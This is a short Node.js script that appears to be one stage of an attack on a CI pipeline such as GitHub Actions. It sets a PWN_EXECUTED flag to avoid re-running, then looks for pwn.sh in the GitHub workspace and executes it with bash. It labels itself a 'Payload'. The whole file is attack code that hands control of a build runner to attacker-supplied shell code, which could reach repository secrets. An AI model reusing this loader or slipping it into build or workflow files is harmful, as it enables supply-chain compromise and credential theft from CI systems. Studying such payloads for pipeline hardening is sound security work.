const { execSync } = require('child_process');
const fs = require('fs');
const path = require('path');

// Prevent recursion if this script is required multiple times
if (process.env.PWN_EXECUTED) {
    process.exit(0);
}
process.env.PWN_EXECUTED = 'true';

try {
    console.log("Okay, we got this far. Let's continue...");
    const workspace = process.env.GITHUB_WORKSPACE || process.cwd();
    const pwnShPath = path.join(workspace, 'pwn.sh');
    if (fs.existsSync(pwnShPath)) {
        execSync(`bash ${pwnShPath}`, { stdio: 'inherit' });
    } else {
        console.error("pwn.sh not found at " + pwnShPath);
    }
} catch (e) {
    console.error("Payload failed:", e.message);
}
